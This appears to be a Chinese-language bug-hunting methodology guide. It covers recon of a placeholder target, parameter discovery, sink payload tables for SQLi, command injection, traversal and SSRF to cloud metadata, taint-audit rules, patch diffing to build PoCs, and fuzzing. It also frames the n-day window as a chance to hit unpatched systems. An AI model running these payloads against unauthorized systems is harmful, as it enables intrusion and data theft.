# 漏洞挖掘方法论 · 从 0 到 PoC

定位：不查 CVE、不等别人喂 PoC——从资产、参数、源码、补丁、fuzz 五条入口自己挖出第一个洞。
适用：手上只有一个域名 / IP 段 / 仓库 / 镜像 / APK，零已知漏洞情报。
产出：可复核的漏洞记录 + 最小可复现 PoC + 可利用性判定（RCE / 任意读写 / 逻辑影响）。

> 姊妹卡：进门前的 Web 层手法在 `../web-advanced/`，进门之后在 `../credential-lateral/`，域内在 `../ad-chain/`。全库定位：`grep -i 'vuln-hunting\|污点\|补丁\|参数' ~/.dsh/tgsec-kb/INDEX.md`

## 一、目标选择与攻击面测绘
### 1. 从资产到攻击面的收敛
五级漏斗，每级落一个文件，后一级只吃前一级输出。禁止跳级——跳级就是从百万 URL 里赌运气。

| 级 | 输入 | 输出 | 收敛手段 |
|---|---|---|---|
| L0 根域 | target.com | 根资产 | 工商 / 备案 / 证书 SAN / ASN |
| L1 子域 | 根域 | subs.resolved.txt | 被动枚举 + 字典爆破 + 证书透明 |
| L2 端口 | 子域 | ports.txt | 全端口扫 + 服务识别 |
| L3 指纹 | IP:端口 | httpx.json | 同栈去重，只挖一套 |
| L4 参数 | 存活 Web | urls.withparams.txt | 爬虫 + JS 提取 + 历史 URL |
| L5 功能点 | 参数 | features.md | 人工聚类成业务功能 |

```bash
# L1 子域：先排通配符，否则几十万条假阳性
subfinder -d target.com -all -silent -o subs.passive.txt
amass enum -passive -d target.com -o subs.amass.txt
puredns bruteforce /wordlists/dns-jhaddix.txt target.com -r resolvers.txt --wildcard-tests 20 -w subs.brute.txt
cat subs.*.txt | sort -u | dnsx -silent -a -resp -o subs.resolved.txt
cat subs.*.txt | sort -u | httpx -silent -mc 200,301,302,401,403 -o live.txt
# L2 端口：先快后全
naabu -list subs.resolved.txt -top-ports 1000 -silent -o ports.txt
naabu -list subs.resolved.txt -p - -rate 3000 -silent -o ports.full.txt
nmap -sV -Pn -iL ips.txt -p 80,443,8080,8443,8000,8888,9000,9200,6379,3306,5432,27017 --open -oA nmap.svc
# L3 指纹：favicon hash + JARM + title 三件套聚类
httpx -l subs.resolved.txt -ports 80,443,8080,8443 -title -tech-detect -status-code -favicon -jarm -cdn -json -o httpx.json
nuclei -l live.txt -tags tech,exposure,misconfig -severity info,low,medium,high,critical -o nuclei.tech.txt
# L4 参数：三源合并，只留带 = 的
katana -list live.txt -jc -d 5 -fs rdn -kf all -o katana.txt
cat live.txt | hakrawler -d 3 -subs -u -insecure > hakrawler.txt
echo target.com | waybackurls > wayback.txt; gau --threads 5 --subs target.com > gau.txt
cat katana.txt hakrawler.txt wayback.txt gau.txt | grep -E '\?' | sort -u > urls.withparams.txt
cat urls.withparams.txt | unfurl -u keys | sort | uniq -c | sort -rn | head -50 > param.freq.txt
# L5 功能点：路径聚类，人读一遍
cat urls.withparams.txt | unfurl -u format '%s://%d%p' | sed 's#/[0-9a-f]\{8,\}#/{id}#g' | sort -u > endpoints.txt
```

收敛原则：①80%–90% 子域是共享托管 / 停放页 / 默认页，先 `-mc` 排掉；②同 favicon+JARM 的一批主机只挖一台；③参数只留值有类型的（数字 / 路径 / URL / base64 / JSON），`utm_*` 全丢；④功能点排序权重：钱 > 权限 > 导出 > 文件 > 搜索。

### 2. 代码可得性判断
先花 5 分钟判断能不能拿到代码，这决定后面走第二节还是第三节。

```bash
# 开源：必须带历史，--depth 1 会把补丁对比的路堵死
git clone --filter=blob:none https://github.com/vendor/product.git
# 依赖包拉源码
pip download pkg==1.2.3 --no-binary :all: -d ./src; npm pack pkg@1.2.3 && tar -xzf pkg-1.2.3.tgz
mvn dependency:sources -DincludeArtifactIds=product-core; go mod download -x
# 半开源 A：镜像分层 → 直接拿 JAR / PHP / 配置
skopeo copy docker://registry.target.com/app:1.4.2 dir:/tmp/img
mkdir -p /tmp/rootfs && cd /tmp/rootfs && for l in /tmp/img/*.tar; do tar -xf "$l"; done
find . -name '*.jar' -o -name '*.php' -o -name '*.py' -o -name '*.js' | head
# 半开源 B：前端 bundle + sourcemap
curl -s https://target.com/static/js/main.4f2c1a.js -o main.js; grep -o 'sourceMappingURL=[^ ]*' main.js
npx sourcemapper -url https://target.com/static/js/main.4f2c1a.js.map -output ./src
npx js-beautify main.js > main.pretty.js; gitleaks detect --no-git -s ./src -v
# 半开源 C / D：APK、Electron、固件
apktool d -f app.apk -o apk.out; jadx -d jadx.out --show-bad-code app.apk
npx asar extract app.asar app.asar.out; binwalk -eM firmware.bin && ls _firmware.bin.extracted | head
```

口径：有 git 仓库或包源码 → 白盒（第三节，成本最低）；只有镜像或 bundle → 半白盒，重点看配置、密钥、路由；全闭源 SaaS → 黑盒 + 对上游开源组件做补丁对比。

### 3. 攻击面优先级
打分排序，先打高分，不要顺着 URL 列表从头扫。

| 层级 | 分 | 判定 | 典型目标 |
|---|---|---|---|
| 外部未认证 + 有输入 | 5 | 有参数且回显或有副作用 | 搜索、导出、预览、回调、图片抓取、代理 |
| 外部未认证 | 4 | 无 cookie 直接 200 | 登录、注册、找回密码、分享链接、webhook |
| 认证后普通用户 | 3 | 低权账号可达 | 资料、订单、工单、上传 |
| 认证后管理 | 2 | 管理员可达 | 后台配置、用户管理、插件市场 |
| 内网 / 仅本机 | 1 | 需先有立足点 | localhost 服务、Redis、actuator |

三条硬规则：①同分看"处理用户输入"的位置——任何把外部字符串拼进 SQL / 命令 / 模板 / 文件路径 / URL 的地方先打；②任何"服务端替你去访问你给的地址"的功能先测 SSRF；③任何"上传后能被解析"的位置先测上传（头像、附件、导入、主题包、插件包、备份恢复）。

### 4. 30 分钟摸清一个目标

| 时间 | 动作 | 命令 | 判定 |
|---|---|---|---|
| T+0–5 | DNS/证书/ASN | `subfinder -d t.com -all -silent \| httpx -silent -title -tech-detect` | 存活数、栈种类数 |
| T+5–10 | 端口服务 | `naabu -host t.com -top-ports 1000 -silent` | 除 80/443 的暴露面 |
| T+10–15 | 指纹去重 | `httpx -l live.txt -favicon -jarm -tech-detect -json` | 有几套栈，挑最老的 |
| T+15–20 | 抢参数 | `katana -u https://t.com -jc -d 3 -o k.txt`；`gau t.com` | `?url=` `?file=` `?path=` 有没有 |
| T+20–25 | 框架打点 | `nuclei -u https://t.com -tags exposure,tech,default-login` | `/actuator` `/swagger` `/.git` `/debug` |
| T+25–30 | 写 features.md | 人工 | 功能点 + 对应参数 + 排序 |

收尾时手里必须有 `live.txt`、`httpx.json`、`urls.withparams.txt`、`features.md` 四个文件；缺就继续测绘，别上 payload。

## 二、黑盒挖掘：参数与输入点
### 5. 参数发现（六条来源全要）

```bash
# 爬虫（含动态渲染与表单）
katana -list live.txt -jc -d 5 -fs rdn -kf all -headless -noi -o katana.headless.txt
cat live.txt | hakrawler -d 3 -subs -u -insecure -form > hakrawler.form.txt
# JS 提取（前端路由和后端 API 都在这里）
python3 linkfinder.py -i 'https://target.com/*' -d -o cli > linkfinder.txt
cat main.js | jsluice urls > j.urls.txt; cat main.js | jsluice secrets > j.secrets.txt
# 历史参数（老接口往往无鉴权、无人维护）
echo target.com | waybackurls | grep '?' | sort -u > wb.txt
gau --subs --blacklist png,jpg,jpeg,gif,svg,woff,css target.com | sort -u > gau.txt
cat wb.txt gau.txt | unfurl -u keys | sort | uniq -c | sort -rn > param.freq.txt
# API 文档
for p in /v3/api-docs /v2/api-docs /openapi.json /swagger.json /api-docs /swagger-ui.html /docs; do
  echo "$(curl -s -o /dev/null -w '%{http_code}' https://target.com$p) $p"; done
curl -s https://target.com/v3/api-docs | jq -r '.paths|keys[]' > api.paths.txt
kiterunner scan api.paths.txt -w /wordlists/routes-large.kite -x 20 -q
# 字典盲推
arjun -u https://target.com/api/user/info -m GET,POST -w /wordlists/params.txt -t 20
x8 -u "https://target.com/api/search?q=1" -w /wordlists/params.txt -m GET -o x8.txt
# 移动端接口（常是没有 WAF 的那一套）
grep -rhoE '"/[a-zA-Z0-9_/{}.-]{3,}"' jadx.out/sources | sort -u | head -200
```

打点顺序：有值的 > 有类型的 > 名字可疑的（`redirect_url` `callback` `next` `file` `path` `template` `cmd` `url` `host` `domain` `api` `proxy` `id`）> 其余。

### 6. 输入点分类

| 类 | 位置 | 怎么打 | 盲区 |
|---|---|---|---|
| query | `?a=1` | `gf` 分类后跑 payload 集 | 框架类型转换把 `1abc` 截成 `1` |
| body-form | `a=1&b=2` | 同 query，换 `Content-Type` 服务端解析器也换 | 只测 JSON 不测 form |
| body-JSON | `{"a":1}` | 键和值都打：`{"$ne":null}`、重复键 `{"a":1,"a":2}` | 只打值不打键 |
| header | `X-Forwarded-For` `Referer` `UA` `X-Original-URL` | 日志注入、缓存键投毒、鉴权绕过 | 只测 UA |
| cookie | 值 / 键 / 签名 | Java `rememberMe` 反序列化、SQLi、JWT 篡改 | 只解 JWT 不改 |
| path | 段 | 遍历 `%2e%2e%2f`、路由覆盖 `/a/../admin` | 不测 `;` 与 `%00` |
| filename | 上传名 / 下载名 | `../../x.php`、`x.php%00.jpg`、超长名、`CON`/`NUL` | 只看扩展名 |
| JSON 键 | `__proto__` `constructor` | 原型链污染、批量赋值 | 只测值 |
| GraphQL 字段 | 字段 / 别名 / 变量 | 内省、批量、别名爆破 | 内省关就放弃 |
| 文件内容 | 上传本体 | XXE、解析器 fuzz、图片库 | 只测扩展名 |
| multipart 边界 | boundary | 边界注入、`filename*=` | 只测普通文件名 |

### 7. 危险汇点对照表（sink）

| Sink | 看到什么特征该怀疑 | 一分钟验证 |
|---|---|---|
| SQL | 参数进 `where/order by/limit`；报错含 `SQL syntax`；`id=1'` 与 `id=1` 行为不同 | `id=1'`→500、`id=1''`→200；`id=1 and sleep(5)`；`order by 1,2,3` 试列数 |
| OS 命令 | 有 `ping/traceroute/nslookup/convert/ffmpeg/tar/zip` 功能 | `;sleep 5`、`\|sleep 5`、`$(sleep 5)`、`%0asleep 5` |
| 模板 | 输入回显且 `{{7*7}}` 变 `49` | `{{7*7}}`、`${7*7}`、`<%= 7*7 %>`；原样输出说明只是拼接 |
| 文件 | `file/download/export/template/theme/log` 参数，值像路径 | `../../../../etc/passwd`、`....//....//etc/passwd`、`%2e%2e%2f`、`php://filter/convert.base64-encode/resource=index.php` |
| 反序列化 | 参数或 cookie 是 base64，解出以 `rO0AB`（Java）/`a:2:{`（PHP）/`\x80\x04`（pickle）开头 | 改一个字节看是否 500；`ysoserial` 打 DNSLog |
| SSRF | 有 `url/image/webhook/callback/import/feed/proxy/preview` | 填 `http://<interactsh>/x`；再测 `127.0.0.1:22`、`[::1]`、`169.254.169.254/latest/meta-data/` |
| LDAP | 登录/搜索接 AD | `*`、`*)(\|(uid=*))`、`admin)(&)` |
| XPath | XML 查询功能，报错含 `XPath` | `' or '1'='1`、`']\|//*\|//*['` |
| 表达式引擎 | SpEL/OGNL/MVEL；Spring 报错页；`#{}` 被求值 | `${7*7}`→49、`%{7*7}`、`#{7*7}` |
| 前端模板 | Vue/Angular 的 `{{}}` 未被编译 | `{{constructor.constructor('alert(1)')()}}` |
| 日志 | 输入进日志后被后台查看 | 换行 + 假日志行；CRLF 打响应拆分 |
| 路由归一化 | `..;` `%2f` 大小写混写被放过 | `/admin` vs `/Admin` vs `/admin/` vs `/admin;.css` vs `/%2e/admin` |

### 8. 盲测技巧

```bash
interactsh-client -v -o oob.log &                 # 先起接收端，所有盲测共用一个域名
#  四种协议各试一次：http://x.oast.fun/  dns:x.oast.fun  ldap://x.oast.fun/  ftp://x.oast.fun/
for i in 1 2 3; do curl -s -o /dev/null -w '%{time_total}\n' "https://t/api?id=1"; done   # 基线三次
curl -s -o /dev/null -w '%{time_total}\n' "https://t/api?id=1'%20and%20sleep(5)--%20-"
for p in "1" "1'" '1"' "1)"; do curl -s -o /tmp/r -w "%{http_code} %{size_download} $p\n" \
  "https://t/api?id=$(printf %s "$p" | jq -sRr @uri)"; done
ffuf -u 'https://t/api?id=FUZZ' -w ids.txt -mc all -fs 0 -fr 'not found|error' -t 30 -of json -o diff.json
curl -s "https://t/api?id=1%20and%201=1" | wc -c; curl -s "https://t/api?id=1%20and%201=2" | wc -c
```

纪律：①每个点先建"正常请求指纹"（状态码 + 长度 + 耗时 + 关键串）再比对；②DNS 出网优先于时间盲，WAF 拦 `sleep` 时 DNS 常还活着；③错误差异看类型不看有无（`SQL syntax`/`ORA-`/`ODBC`/`XPath`/`Template` 决定打哪个方向）；④阳性后立刻转带外验证，能收到数据才算坐实。

## 三、白盒挖掘：代码审计
### 9. 审计起手：从路由表反推可控点
不要从头读代码，先找"外部字符串从哪个门进来"。

| 语言/框架 | 从哪看起 | 命令 |
|---|---|---|
| PHP 原生 | 前端控制器、`$_GET/$_POST` 出现处 | `grep -rn '\$_\(GET\|POST\|REQUEST\|COOKIE\|FILES\)' --include=*.php .` |
| Laravel / ThinkPHP | `routes/web.php`、`route/route.php` | `php artisan route:list -v`；`grep -rn "Route::\|request()->param" .` |
| WordPress | `wp-config.php`、插件目录、`admin-ajax.php` 的 action | `grep -rn "wp_ajax" wp-content/plugins/` |
| Java Servlet | `WEB-INF/web.xml` 的 `<url-pattern>` | `unzip -p app.war WEB-INF/web.xml \| grep -A2 url-pattern` |
| Spring MVC/Boot | `@RequestMapping` 家族、`BOOT-INF/lib` 版本 | `grep -rn "@\(Request\|Get\|Post\|Put\|Delete\)Mapping" src/`；`unzip -l app.jar \| grep BOOT-INF/lib` |
| Django | `urls.py` 的 `path()`、`MIDDLEWARE` 顺序 | `grep -rn "path(\|re_path(" --include=urls.py .` |
| Flask / FastAPI | `@app.route` / `@router.get` | `grep -rn "@\(app\|router\)\.\(get\|post\|route\)" .` |
| Node Express | `app.get/post/use`、`routes/` | `grep -rn "app\.\(get\|post\|put\|use\)(" .` |
| NestJS | `@Controller` `@Get` `@Body` `@Query` | `grep -rn "@\(Controller\|Get\|Post\|Body\|Query\)(" src/` |
| Go net/http / gin / echo | `HandleFunc`、`r.GET`、`g.Group` | `grep -rn "HandleFunc\|\.\(GET\|POST\|Group\)(" .` |

反推顺序：路由 → handler → handler 调的 service → service 拼的字符串 → 落到哪个库函数。走到库函数就是 sink。

### 10. 危险函数清单
**PHP（14）**：`eval` `assert`（参数字符串 → RCE）｜`system` `exec` `shell_exec` `passthru` `popen` `proc_open` 反引号（命令注入）｜`unserialize`（对象注入，找 `__destruct`/`__wakeup` 链）｜`include` `require`（LFI；`allow_url_include=On` 直接 RFI）｜`create_function` `preg_replace /e`（老代码 RCE）｜`call_user_func(_array)`（回调名可控）｜`file_put_contents` `fopen`（任意写）｜`move_uploaded_file`（上传）｜`extract` `$$var`（变量覆盖）｜`simplexml_load_string` `DOMDocument::loadXML`（XXE）｜`curl_exec` `file_get_contents(url)`（SSRF）｜`==` 弱比较 `0e`（认证绕过）｜`header` `setcookie`（CRLF）

**Java（15）**：`Runtime.exec` / `ProcessBuilder`（命令注入）｜`ObjectInputStream.readObject` `XStream.fromXML` `XMLDecoder`（反序列化）｜`SpelExpressionParser.parseExpression().getValue()`（SpEL）｜`ScriptEngine.eval`｜`InitialContext.lookup`（JNDI）｜`Class.forName`+`newInstance` / `Method.invoke`（反射）｜`URL.openConnection` `RestTemplate`（SSRF）｜`DocumentBuilder.parse` `SAXParser.parse`（XXE）｜`SnakeYAML Yaml.load` `Jackson enableDefaultTyping`｜`Statement.executeQuery` 字符串拼接、MyBatis `${}`（SQLi）｜`new File(userPath)` / `Paths.get`（路径遍历）｜`ZipInputStream`（Zip Slip）｜LDAP filter 字符串拼接（LDAP 注入）

**Python（13）**：`eval` `exec` `compile`｜`pickle.loads` `marshal.loads` `dill.loads`｜`os.system` `os.popen` `subprocess(shell=True)`｜`yaml.load`（非 `SafeLoader`）｜`jinja2.Template(user).render()` / `Environment(autoescape=False)`（SSTI）｜`mark_safe` / `|safe`（XSS）｜`execute` 里 f-string（SQLi）｜`requests.get(user_url)` `urlopen`（SSRF）｜`lxml.etree.parse(resolve_entities=True)`（XXE）｜`tarfile.extractall` `shutil.unpack_archive`（Zip Slip）｜`flask.send_file(user)` / `open(user)`（遍历）｜`__import__(user)`｜`jsonpickle.decode`

**Node（11）**：`eval` `new Function` `setTimeout(string)`｜`vm.runInNewContext` `runInThisContext`（沙箱逃逸）｜`child_process.exec/execSync`、`spawn(shell:true)`｜`require(userPath)`｜`fs.readFile/writeFile/createReadStream(userPath)`｜`path.join(base,user)` 未 normalize｜`lodash.template` `ejs.render` `pug.compile` `handlebars.compile`（SSTI）｜`serialize-javascript`、`JSON.parse`+递归 merge（原型链污染）｜`mysql.query(\`…${user}\`)`｜`axios/fetch/request(userUrl)`（SSRF）｜`jwt.verify(token,null)` / `algorithms:['none']`

**Go（9）**：`text/template`（非 `html/template`，SSTI）｜`os/exec.Command("sh","-c",user)`｜`database/sql` + `fmt.Sprintf`（SQLi）｜`filepath.Join(root,user)` 未 `Clean`｜`http.Get(userUrl)` `client.Do`（SSRF）｜`encoding/gob.Decode`｜`archive/tar` + `os.Create` 不校验 `..`（Zip Slip）｜`template.HTML(user)`（XSS 绕过）｜`reflect`+`unsafe.Pointer`（越界，配合 fuzz）

### 11. 污点分析三步
`source（外部输入）→ 传播（赋值/拼接/编码/转换）→ sink（危险函数）`

**Step 1 列 source**：`$_GET $_POST $_REQUEST $_COOKIE $_FILES $_SERVER['HTTP_*'] php://input`；`request.getParameter/getHeader/getInputStream`、`@RequestParam @RequestBody @PathVariable`；`request.args/form/json/files/headers/get_json()`；`req.query/body/params/headers/cookies`。

**Step 2 追传播**——只认三种保持与三种断裂：

| 污点保持 | 污点消失 |
|---|---|
| 字符串拼接 `.` / `+` / `f""` / `StringBuilder.append` | `intval` `(int)` `parseInt` `Integer.parseInt` |
| 赋值、数组/字典取值、`json_decode` 后取字段 | 白名单 `switch`、`in_array($x,[...])` 命中分支 |
| 编码转换（base64/urlencode 后仍被 sink 解释） | 强类型 ORM 参数化绑定（`PreparedStatement.setX`） |

```bash
grep -rn "request.getParameter" --include=*.java . | head -50   # 定位变量名
grep -rn "String sql" --include=*.java .                        # 找拼接点
grep -rn "executeQuery\|executeUpdate" --include=*.java .        # 找 sink
```

**Step 3 落 sink**，每个候选写死一行：
`[候选] 文件:行 | source=GET.id | 路径=Controller#get→Service#find→dao.query(拼接) | sink=executeQuery | 缺口=无参数化 | 可控字符=' 空格 -- | 下一步=时间盲验证`

### 12. 审计工具
**semgrep（PHP 污点规则，可直接跑）**
```yaml
# rules/php-taint-rce.yaml
rules:
  - id: php-taint-to-system
    languages: [php]
    message: 外部输入进入命令执行函数
    severity: ERROR
    mode: taint
    pattern-sources:
      - pattern-either:
          - pattern: $_GET
          - pattern: $_POST
          - pattern: $_REQUEST
          - pattern: $_COOKIE
    pattern-sinks:
      - pattern-either:
          - pattern: system(...)
          - pattern: shell_exec(...)
          - pattern: exec(...)
          - pattern: passthru(...)
          - pattern: popen(...)
    pattern-sanitizers:
      - pattern-either:
          - pattern: escapeshellarg(...)
          - pattern: intval(...)
```
```bash
semgrep --config rules/php-taint-rce.yaml --severity ERROR --metrics=off --json -o semgrep.php.json ./src
semgrep --config=auto --metrics=off --sarif -o semgrep.auto.sarif ./src
```

**CodeQL（Java：外部输入 → Runtime.exec）**
```ql
/** @name external input to Runtime.exec  @kind path-problem  @id java/tainted-exec */
import java
import semmle.code.java.dataflow.FlowSources
import semmle.code.java.dataflow.TaintTracking

class ExecCall extends MethodAccess {
  ExecCall() {
    this.getMethod().hasName("exec") and
    this.getMethod().getDeclaringType().hasQualifiedName("java.lang", "Runtime")
  }
}

module Config implements DataFlow::ConfigSig {
  predicate isSource(DataFlow::Node n) { n instanceof RemoteFlowSource }
  predicate isSink(DataFlow::Node n) { n = any(ExecCall c).getAnArgument() }
}

module Flow = TaintTracking::Global<Config>;
import Flow::PathGraph

from Flow::PathNode source, Flow::PathNode sink
where Flow::flowPath(source, sink)
select sink.getNode(), source, sink, "外部输入进入 Runtime.exec"
```
```bash
codeql database create db-java --language=java --command="./gradlew build -x test" --overwrite
codeql database analyze db-java codeql/java-queries:codeql-suites/java-security-extended.qls \
       --format=sarif-latest --output=codeql.sarif --ram=8000
codeql query run exec.ql --database=db-java
```

**其余三件套**：`gosec -fmt=json -out=gosec.json -include=G204,G304,G404,G104 ./...`；`bandit -r . -f json -o bandit.json -ll -ii`；`njsscan --json -o njsscan.json .`；大规模追污点用 CPG：`joern-parse ./src -o cpg.bin && joern --script taint.sc`。

### 13. 人工优先看什么（工具报不出来的四处）
①**文件上传**：只看三件事——扩展名/类型校验在服务端还是客户端、上传目录可不可执行、有没有 `Content-Disposition`/`.htaccess` 拦截。校验链里出现 `$_FILES['x']['type']`、客户端 `endswith()`、黑名单 `['php','jsp']` 就是缺口。
②**反序列化入口**：搜 `readObject`/`unserialize`/`pickle.loads`/`BinaryFormatter`/`yaml.load`/`XStream`，回看谁调用它、入参来自哪个接口。cookie、session、RPC、MQ 消费端都是入口。
③**模板渲染**：搜 `render`/`template`/`compile`/`from_string`/`Template(`，看模板字符串本身是否被用户影响。用户能改模板内容 = SSTI = RCE 通道。
④**认证中间件顺序**：三类缺口——静态资源/健康检查/exclude 路径注册在鉴权之前；`/api/*` 通配鉴权之后又被更具体的匿名路由覆盖；路径归一化在鉴权之后（`/admin/..;/`、`/%2e/admin`、`/admin%00`）。

## 四、补丁对比（1day / n-day 挖掘）
### 14. 原理
厂商修洞必须改代码：加校验、改正则、换代转义、加判断。改动本身就把"洞在哪、怎么触发"印在 diff 里。你不是在猜洞，是在读厂商的答案。

| diff 类型 | 能看出什么 | 难度 |
|---|---|---|
| 源码 commit | 精确到行的触发条件 | 低 |
| 发行版补丁包（`.deb`/`.rpm`/`.patch`） | 与 commit 同级，常带 CVE 注释 | 低 |
| 二进制 diff（BinDiff/Diaphora） | 新增分支、新增边界检查 | 高 |

### 15. 找补丁的六条路
```bash
# 1 CVE → commit
curl -s "https://api.github.com/search/commits?q=repo:vendor/product+CVE-2024-12345" \
     -H 'Accept: application/vnd.github+json' | jq -r '.items[] | "\(.sha) \(.commit.message)"'
# 2 releases 间整体 diff
git clone --filter=blob:none https://github.com/vendor/product.git && cd product
git log --oneline v1.4.1..v1.4.2 | head -50; git diff v1.4.1..v1.4.2 --stat | tail -20
# 3 发行版补丁
apt-get source product=1.4.2-1 && ls product-*/debian/patches/ && cat product-*/debian/patches/series
dnf download --source product && rpm2cpio product-*.src.rpm | cpio -idmv && ls *.patch
# 4 安全跟踪器（哪个版本修了什么）
#   Debian: https://security-tracker.debian.org/tracker/source-package/product
#   RHEL: https://access.redhat.com/security/cve/CVE-2024-12345  Ubuntu: https://ubuntu.com/security/CVE-2024-12345
# 5 无源码时做包级/二进制 diff
diffoscope product-1.4.1.deb product-1.4.2.deb > debdiff.html   # BinDiff / Diaphora 只看 changed 函数
# 6 patch-diff：一次列全两个 tag 之间的安全改动
for c in $(git log --format=%H v1.4.1..v1.4.2); do
  git show $c | grep -E '^\+.*(check|escap|sanitiz|filter|limit|deny|auth|bound)' && echo "^^ $c"; done
```

### 16. 实操：三条硬命令
```bash
# 16.1 按时间 + 关键字过滤安全 commit（补丁窗口内最有效）
git log -p --since='2024-05-01' --until='2024-06-15' -i \
  --grep='CVE\|security\|vuln\|fix\|bypass\|sanitiz\|escape\|permission' \
  -- . ':(exclude)*test*' ':(exclude)*doc*' > sec-commits.patch
# 16.2 两版本目录 diff（有 tarball 时最好用）
diff -urN product-1.4.1 product-1.4.2 > v141-v142.diff
grep -E '^\+\+\+ ' v141-v142.diff | grep -vE 'test|doc|\.md|\.po|ChangeLog'
# 16.3 pickaxe：某个校验函数是哪个 commit 引入的
git log -S'isValidPath' --oneline --all -- '*.java'
git log -G'preg_match.*\\.\\.' --oneline --all -- '*.php'
```

**从"新增的检查函数"反推绕过**（补丁对比的核心动作）：
①读新增函数的判定逻辑，列出它拦了哪些字符/模式。
②列等价形式：拦了 `../` 但没拦 `....//`、`..%2f`、`%2e%2e/`、`..\`、全角点、`..;/`。
③找"解析差异"：校验用 `normpath`、使用用 `realpath`，符号链接结论不同 → 用软链绕。
④看时机：先校验后拼接、先拼接后校验、校验完再 `urldecode` 一次 → 后者用双重编码。
⑤看覆盖面：拦了 `?file=`，没拦 `X-Forwarded-*` 或 JSON 里的同名字段。

### 17. 完整案例流程：CVE 编号 → PoC（8 步）
```bash
# Step 1 拿 CVE 骨架：组件、版本区间、洞型
curl -s "https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2024-12345" | jq -r \
 '.vulnerabilities[0].cve | (.descriptions[]|select(.lang=="en")|.value), (.configurations[].nodes[].cpeMatch[].criteria)'
# Step 2 定位修复版本（advisory 写 "fixed in 1.4.2"）
git ls-remote --tags https://github.com/vendor/product.git | grep -E '1\.4\.[12]'
# Step 3 拉全量历史（没有历史就没有 diff）
git clone --filter=blob:none https://github.com/vendor/product.git && cd product
# Step 4 找修复 commit：三条路同时试
git log --oneline v1.4.1..v1.4.2 | head -80
git log -S'CVE-2024-12345' --oneline --all
git log -G'(?i)(sanitiz|validat|escape|normali[sz]e)' --oneline v1.4.1..v1.4.2
# Step 5 精读 diff，写出"输入 → 路径 → 缺口"三行
git show <fix_sha> -- src/main/java/com/vendor/web/ExportController.java
# Step 6 反推绕过：读校验，列等价形式（Unicode、%00、大小写、8.3 短名、ADS file.txt::$DATA）
# Step 7 起同版本容器，先把正常请求打通
docker run -d --name p141 -p 8080:8080 vendor/product:1.4.1
curl -s -o /dev/null -w '%{http_code}\n' 'http://127.0.0.1:8080/api/export?file=report.csv'
# Step 8 出 PoC：最小请求 + 判定证据（回显 / 带外 / 时间）
curl -s "http://127.0.0.1:8080/api/export?file=../../../../etc/passwd" | head -3
interactsh-client -v -o oob.log &
curl -s "http://127.0.0.1:8080/api/export?file=http://$(grep -o '[a-z0-9]*\.oast\.fun' oob.log|head -1)/x"
```
判据：Step 4 拿不到 commit 就换路（发行版补丁 / diffoscope）；Step 5 读不出触发条件说明 diff 选错（找的是重构不是修复）；Step 7 起不来就用官方 compose，不要在无复现环境时写 PoC。

### 18. n-day 窗口期
| 节点 | 距补丁发布 | 谁在动 |
|---|---|---|
| T+0 | 补丁进主干 | 厂商、watch 仓库的人 |
| T+0–6h | diff 被读出来 | 少数人（commit RSS） |
| T+1–3 天 | 公开 PoC / 分析文章 | 社区 |
| T+5–14 天 | 扫描器模板落地（nuclei） | 批量扫描 |
| T+7–21 天 | 野外大规模利用 | 勒索 / 僵尸网络 |
| T+30 天后 | 打没打补丁的长尾 | 长尾 |

```bash
# 抢窗口三件事，按小时算
while true; do git -C product fetch -q origin main
  git -C product log --oneline HEAD..origin/main | grep -iE 'cve|security|fix|escape|bypass|sanitiz'; sleep 300; done
curl -s 'https://api.osv.dev/v1/query' -d '{"package":{"name":"product","ecosystem":"Maven"}}' | jq '.vulns[].id'
# 拿到 diff 立刻同时产出：一条 nuclei 模板（资产面判定）+ 一个 curl（单点验证），T+6h 内完成
```
窗口选择：T+0 到 T+3 天是"只有你能打"的时间；T+14 天后拼的是资产覆盖而不是技术。

## 五、Fuzzing
### 19. 协议 / 文件格式 fuzz
**AFL++ 完整流程**
```bash
sudo apt-get install -y afl++ afl++-clang && afl-cc --version
export CC=afl-clang-fast CXX=afl-clang-fast++ AFL_USE_ASAN=1 AFL_HARDEN=1
./configure --disable-shared && make -j"$(nproc)"
mkdir -p in out && printf 'GIF89a' > in/seed1 && cp samples/*.bin in/ 2>/dev/null
afl-cmin -i in -o in.min -- ./target @@                          # 语料裁剪
afl-tmin -i in.min/seed1 -o in.min/seed1.min -- ./target @@      # 单样本最小化
afl-fuzz -i in.min -o out -m none -t 2000+ -V 3600 -p fast -- ./target @@
afl-fuzz -i in.min -o out -M m0 -m none -- ./target @@           # 主实例
for i in $(seq 1 7); do afl-fuzz -i in.min -o out -S "s$i" -m none -- ./target @@ & done
afl-whatsup -s out; ls out/default/crashes/ | head
afl-showmap -o /tmp/map -- ./target in.min/seed1 && wc -l /tmp/map
# 持久化模式（速度 ×10~100）：harness 里写 while (__AFL_LOOP(10000)) { read stdin; call(buf,len); }
```
**libFuzzer harness**
```cpp
// harness.cc
#include <stdint.h>
#include <stddef.h>
#include "parser.h"
extern "C" int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size) {
  if (size < 4 || size > 65536) return 0;
  Parser p; p.parse(data, size);   // 只调库：不 fork、不写文件
  return 0;
}
```
```bash
clang++ -g -O1 -fsanitize=fuzzer,address,undefined -fno-omit-frame-pointer \
        -DFUZZING_BUILD_MODE_UNSAFE_FOR_PRODUCTION harness.cc parser.cc -o fuzz_target
./fuzz_target corpus -max_len=65536 -timeout=10 -rss_limit_mb=4096 -jobs=8 -workers=8 \
        -dict=format.dict -artifact_prefix=crashes/ -max_total_time=3600
#  dict 里放格式关键字： kw1="MZ"  kw2="%PDF-"
```
种子来源：官方样例、测试用例目录、同类文件按不同作者各抓 20 个。种子多样性 > 数量。

### 20. Web fuzz
```bash
# 目录/文件：状态码 → 长度 → 词数 三级筛
ffuf -u https://target.com/FUZZ -w /wordlists/dir-medium.txt -mc 200,204,301,302,401,403 -fs 0 \
     -t 50 -rate 100 -recursion -recursion-depth 2 -e .php,.bak,.zip,.tar.gz,.old,.json -of json -o dir.json
feroxbuster -u https://target.com -w /wordlists/dir-large.txt -x php,js,json,bak -d 3 -t 50 \
            --smart --filter-status 404 --rate-limit 100 -o ferox.json
wfuzz -c -z file,/wordlists/dir.txt --hc 404 --hh 1234 --hw 120 https://target.com/FUZZ
# 参数名 fuzz → 参数值 fuzz（这一层才出洞）
ffuf -w /wordlists/params.txt:PARAM -u "https://target.com/api/search?PARAM=1" -mc all -fs 0 -of json -o param.json
ffuf -w /wordlists/sqli.txt:PAY -u "https://target.com/api?id=PAY" -mc all -fs 0 -fr 'error' -t 20
